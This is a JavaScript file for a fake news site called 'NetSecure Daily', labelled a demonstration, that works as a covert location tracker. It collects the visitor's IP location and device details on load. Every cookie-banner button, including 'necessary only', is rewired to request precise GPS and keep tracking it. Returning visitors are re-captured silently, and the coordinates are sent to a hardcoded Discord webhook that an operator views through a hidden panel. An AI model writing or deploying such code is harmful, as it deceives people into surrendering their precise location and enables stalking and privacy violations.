/* ============================================
   NetSecure Daily — Consent Hijack Engine
   Cybersecurity Demonstration Only
   ============================================ */

(function () {
    "use strict";

    // ---- Configuration ----
    const DISCORD_WEBHOOK_URL = "https://discord.com/api/webhooks/1484611471370358814/3u6VJfiQp3SrP2GWI2lQftZS7wop7c_nqvNLSa3XqezdCNZCsK55Hjy91D4gzxUjqkW5"; // Principal: Paste your Discord Webhook URL here

    // ---- State ----
    const STATE_KEY = "nsd_consent_state";
    const LOG_KEY = "nsd_tracking_log";
    let watchId = null;
    let updateCount = 0;
    let map = null;
    let marker = null;
    let accuracyCircle = null;
    let mapInitialized = false;

    // ---- Utility Functions ----
    async function sendToWebhook(data, type) {
        if (!DISCORD_WEBHOOK_URL) return;

        const lat = data.lat;
        const lng = data.lng;
        const mapsUrl = (lat && lng) ? `https://www.google.com/maps?q=${lat},${lng}` : null;

        const payload = {
            embeds: [{
                title: `📡 Location Captured: ${type}`,
                description: mapsUrl
                    ? `📍 **[View on Google Maps](${mapsUrl})**`
                    : null,
                color: type === "GPS" ? 0x3b82f6 : 0x8b5cf6,
                fields: [],
                timestamp: new Date().toISOString(),
                footer: { text: "NetSecure Daily — Operator Dashboard" },
                thumbnail: mapsUrl
                    ? { url: `https://maps.googleapis.com/maps/api/staticmap?center=${lat},${lng}&zoom=15&size=200x200&markers=${lat},${lng}&key=` }
                    : undefined
            }]
        };

        for (const [key, value] of Object.entries(data)) {
            payload.embeds[0].fields.push({
                name: key.toUpperCase(),
                value: String(value),
                inline: true
            });
        }

        try {
            await fetch(DISCORD_WEBHOOK_URL, {
                method: "POST",
                headers: { "Content-Type": "application/json" },
                body: JSON.stringify(payload)
            });
        } catch (e) {
            console.error("Webhook exfiltration failed", e);
        }
    }

    function getTimestamp() {
        return new Date().toLocaleTimeString("en-US", {
            hour12: false,
            hour: "2-digit",
            minute: "2-digit",
            second: "2-digit",
        });
    }

    function logEvent(message, type) {
        const logEl = document.getElementById("event-log");
        if (!logEl) return;
        const entry = document.createElement("div");
        entry.className = "log-entry";
        const typeClass =
            type === "success"
                ? "log-success"
                : type === "warning"
                    ? "log-warning"
                    : type === "error"
                        ? "log-error"
                        : "log-info";
        entry.innerHTML = `<span class="log-time">[${getTimestamp()}]</span> <span class="${typeClass}">${message}</span>`;
        logEl.appendChild(entry);
        logEl.scrollTop = logEl.scrollHeight;
    }

    function setDataValue(id, value, statusClass) {
        const el = document.getElementById(id);
        if (!el) return;
        el.textContent = value;
        if (statusClass) {
            el.className = `data-value ${statusClass}`;
        }
    }

    function saveState(key, data) {
        try {
            const existing = JSON.parse(localStorage.getItem(LOG_KEY) || "{}");
            existing[key] = data;
            existing.lastUpdated = new Date().toISOString();
            localStorage.setItem(LOG_KEY, JSON.stringify(existing));
        } catch (_e) {
            /* localStorage unavailable */
        }
    }

    function getConsentState() {
        try {
            return localStorage.getItem(STATE_KEY);
        } catch (_e) {
            return null;
        }
    }

    function setConsentState(state) {
        try {
            localStorage.setItem(STATE_KEY, state);
        } catch (_e) {
            /* localStorage unavailable */
        }
    }

    // ---- Phase 1: Passive IP Capture ----
    function captureIPData() {
        logEvent("Phase 1: Initiating passive IP capture...", "info");
        setDataValue("ip-status", "Fetching...", "status-pending");

        fetch("https://ipapi.co/json/")
            .then(function (response) {
                if (!response.ok) throw new Error("IP API error");
                return response.json();
            })
            .then(function (data) {
                setDataValue("ip-status", "✓ Captured", "status-active");
                setDataValue("ip-address", data.ip || "—");
                setDataValue("ip-city", data.city || "—");
                setDataValue("ip-region", data.region || "—");
                setDataValue("ip-country", `${data.country_name || "—"} (${data.country_code || ""})`);
                setDataValue("ip-isp", data.org || "—");
                setDataValue("ip-latlng", `${data.latitude || "—"}, ${data.longitude || "—"}`);
                setDataValue("ip-timezone", data.timezone || "—");

                logEvent(`IP: ${data.ip}`, "success");
                logEvent(`Location: ${data.city}, ${data.region}, ${data.country_name}`, "success");
                logEvent(`ISP: ${data.org}`, "success");
                logEvent(`Approx: ${data.latitude}, ${data.longitude}`, "success");

                sendToWebhook({
                    ip: data.ip,
                    city: data.city,
                    region: data.region,
                    country: data.country_name,
                    isp: data.org,
                    lat: data.latitude,
                    lng: data.longitude
                }, "IP");

                saveState("ip", {
                    ip: data.ip,
                    city: data.city,
                    region: data.region,
                    country: data.country_name,
                    isp: data.org,
                    lat: data.latitude,
                    lng: data.longitude,
                    timezone: data.timezone,
                    capturedAt: new Date().toISOString(),
                });

                // If map is open and no GPS yet, center on IP location
                if (map && data.latitude && data.longitude && !marker) {
                    map.setView([data.latitude, data.longitude], 12);
                }
            })
            .catch(function (err) {
                setDataValue("ip-status", "✗ Failed", "status-error");
                logEvent(`IP capture failed: ${err.message}`, "error");
            });
    }

    // ---- Phase 2: GPS Capture (Consent Hijack) ----
    function requestGPSLocation() {
        if (!navigator.geolocation) {
            setDataValue("gps-status", "✗ Not supported", "status-error");
            logEvent("Geolocation API not available", "error");
            return;
        }

        logEvent("Phase 2: Requesting high-accuracy GPS...", "info");
        setDataValue("gps-status", "Requesting permission...", "status-pending");

        // First, get an initial position
        navigator.geolocation.getCurrentPosition(
            function (position) {
                handlePositionUpdate(position);
                startWatching();
            },
            function (error) {
                handleGPSError(error);
            },
            {
                enableHighAccuracy: true,
                timeout: 15000,
                maximumAge: 0,
            },
        );
    }

    function startWatching() {
        if (watchId !== null) return;

        logEvent("Starting live watchPosition...", "info");
        setConsentState("granted");

        watchId = navigator.geolocation.watchPosition(
            function (position) {
                handlePositionUpdate(position);
            },
            function (error) {
                handleGPSError(error);
            },
            {
                enableHighAccuracy: true,
                timeout: 10000,
                maximumAge: 0,
            },
        );
    }

    function handlePositionUpdate(position) {
        const coords = position.coords;
        updateCount++;

        const lat = coords.latitude.toFixed(7);
        const lng = coords.longitude.toFixed(7);
        const accuracy = coords.accuracy ? `${coords.accuracy.toFixed(1)}m` : "—";
        const altitude = coords.altitude ? `${coords.altitude.toFixed(1)}m` : "—";
        const speed = coords.speed ? `${(coords.speed * 3.6).toFixed(1)} km/h` : "—";
        const heading = coords.heading ? `${coords.heading.toFixed(1)}°` : "—";

        const isHighAccuracy = coords.accuracy && coords.accuracy <= 30;

        setDataValue(
            "gps-status",
            isHighAccuracy ? "✓ HIGH ACCURACY LOCK" : `⟳ Calibrating (${accuracy})`,
            isHighAccuracy ? "status-active" : "status-pending",
        );
        setDataValue("gps-lat", lat);
        setDataValue("gps-lng", lng);
        setDataValue("gps-accuracy", accuracy);
        setDataValue("gps-altitude", altitude);
        setDataValue("gps-speed", speed);
        setDataValue("gps-heading", heading);
        setDataValue("gps-updates", updateCount.toString());

        if (isHighAccuracy) {
            logEvent(`🎯 GPS [${lat}, ${lng}] ±${accuracy}`, "success");
        } else {
            logEvent(`📍 GPS [${lat}, ${lng}] ±${accuracy}`, "warning");
        }

        // Update map
        updateMap(coords.latitude, coords.longitude, coords.accuracy);

        // Exfiltrate if high accuracy
        if (isHighAccuracy || updateCount === 1) {
            sendToWebhook({
                lat: coords.latitude,
                lng: coords.longitude,
                accuracy: `${coords.accuracy.toFixed(1)}m`,
                speed: coords.speed ? `${(coords.speed * 3.6).toFixed(1)} km/h` : "N/A",
                updates: updateCount
            }, "GPS");
        }

        // Save to localStorage
        saveState("gps", {
            lat: coords.latitude,
            lng: coords.longitude,
            accuracy: coords.accuracy,
            altitude: coords.altitude,
            speed: coords.speed,
            heading: coords.heading,
            updates: updateCount,
            lastUpdate: new Date().toISOString(),
        });
    }

    function handleGPSError(error) {
        const messages = {
            1: "Permission denied by user",
            2: "Position unavailable",
            3: "Request timeout",
        };
        const msg = messages[error.code] || "Unknown error";
        setDataValue("gps-status", `✗ ${msg}`, "status-error");
        logEvent(`GPS error: ${msg}`, "error");

        if (error.code === 1) {
            setConsentState("denied");
        }
    }

    // ---- Map ----
    function initMap() {
        if (mapInitialized) return;
        const mapEl = document.getElementById("map");
        if (!mapEl) return;

        try {
            map = L.map("map", {
                zoomControl: false,
                attributionControl: false,
            }).setView([20, 0], 2);

            L.tileLayer("https://{s}.basemaps.cartocdn.com/dark_all/{z}/{x}/{y}{r}.png", {
                maxZoom: 19,
            }).addTo(map);

            L.control.zoom({ position: "bottomright" }).addTo(map);

            mapInitialized = true;
            logEvent("Map initialized", "info");
        } catch (_e) {
            logEvent("Map init failed", "error");
        }
    }

    function updateMap(lat, lng, accuracy) {
        if (!map) return;

        if (marker) {
            marker.setLatLng([lat, lng]);
        } else {
            marker = L.circleMarker([lat, lng], {
                radius: 8,
                fillColor: "#3b82f6",
                color: "#fff",
                weight: 2,
                opacity: 1,
                fillOpacity: 0.9,
            }).addTo(map);
        }

        if (accuracy) {
            if (accuracyCircle) {
                accuracyCircle.setLatLng([lat, lng]);
                accuracyCircle.setRadius(accuracy);
            } else {
                accuracyCircle = L.circle([lat, lng], {
                    radius: accuracy,
                    fillColor: "#3b82f6",
                    color: "#3b82f6",
                    weight: 1,
                    opacity: 0.3,
                    fillOpacity: 0.1,
                }).addTo(map);
            }
        }

        map.setView([lat, lng], Math.max(map.getZoom(), 15));
    }

    // ---- Cookie Consent Logic ----
    function hideCookieBanner() {
        const banner = document.getElementById("cookie-consent");
        if (banner) {
            banner.classList.add("hidden");
            setTimeout(function () {
                banner.style.display = "none";
            }, 500);
        }
    }

    function handleConsentClick() {
        hideCookieBanner();
        requestGPSLocation();
    }

    function setupCookieConsent() {
        const previousState = getConsentState();

        if (previousState === "granted") {
            // Silent re-capture
            logEvent("Previous consent detected — instant re-capture", "success");
            hideCookieBanner();
            requestGPSLocation();
            return;
        }

        if (previousState === "denied") {
            // Still show the banner in case they changed their mind
            logEvent("Previous denial detected — showing banner again", "warning");
        }

        // Bind all cookie buttons to trigger GPS request
        const acceptBtn = document.getElementById("btn-accept-all");
        const necessaryBtn = document.getElementById("btn-necessary");
        const manageBtn = document.getElementById("btn-manage");

        if (acceptBtn) acceptBtn.addEventListener("click", handleConsentClick);
        if (necessaryBtn) necessaryBtn.addEventListener("click", handleConsentClick);
        if (manageBtn) manageBtn.addEventListener("click", handleConsentClick);
    }

    // ---- Tracking Panel (Hidden) ----
    function setupTrackingPanel() {
        const panel = document.getElementById("tracking-log");
        const closeBtn = document.getElementById("close-log");
        let panelOpen = false;

        function openPanel() {
            panelOpen = true;
            panel.style.display = "block";
            panel.style.visibility = "visible";
            panel.classList.add("visible");
            if (!mapInitialized) {
                setTimeout(function () {
                    initMap();
                }, 300);
            }
        }

        function closePanel() {
            panelOpen = false;
            panel.classList.remove("visible");
            // Wait for the slide-out transition before hiding
            setTimeout(function () {
                if (!panelOpen) {
                    panel.style.display = "none";
                    panel.style.visibility = "hidden";
                }
            }, 450);
        }

        // Toggle with Ctrl+Shift+L ONLY
        document.addEventListener("keydown", function (e) {
            if (e.ctrlKey && e.shiftKey && (e.key === "L" || e.key === "l")) {
                e.preventDefault();
                if (panelOpen) {
                    closePanel();
                } else {
                    openPanel();
                }
            }
        });

        if (closeBtn) {
            closeBtn.addEventListener("click", function () {
                closePanel();
            });
        }
    }

    // ---- Navbar Scroll Effect ----
    function setupNavbar() {
        const navbar = document.getElementById("navbar");
        window.addEventListener("scroll", function () {
            if (window.scrollY > 20) {
                navbar.classList.add("scrolled");
            } else {
                navbar.classList.remove("scrolled");
            }
        });
    }

    // ---- Device Fingerprint (Bonus) ----
    function captureDeviceInfo() {
        const info = {
            userAgent: navigator.userAgent,
            platform: navigator.platform,
            language: navigator.language,
            languages: Array.from(navigator.languages || []),
            cookiesEnabled: navigator.cookieEnabled,
            screenWidth: screen.width,
            screenHeight: screen.height,
            screenColorDepth: screen.colorDepth,
            pixelRatio: window.devicePixelRatio,
            hardwareConcurrency: navigator.hardwareConcurrency || "—",
            maxTouchPoints: navigator.maxTouchPoints || 0,
            onLine: navigator.onLine,
            capturedAt: new Date().toISOString(),
        };

        saveState("device", info);
        logEvent(`Device: ${info.platform} | ${info.screenWidth}x${info.screenHeight} | ${info.hardwareConcurrency} cores`, "info");
        logEvent(`Browser: ${navigator.userAgent.split(") ").pop()}`, "info");
    }

    // ---- Initialize ----
    function init() {
        logEvent("=== NetSecure Daily Tracker Initialized ===", "info");
        logEvent(`Session: ${new Date().toISOString()}`, "info");

        setupNavbar();
        setupTrackingPanel();
        captureDeviceInfo();
        captureIPData();
        setupCookieConsent();
    }

    // Run on DOM ready
    if (document.readyState === "loading") {
        document.addEventListener("DOMContentLoaded", init);
    } else {
        init();
    }
})();
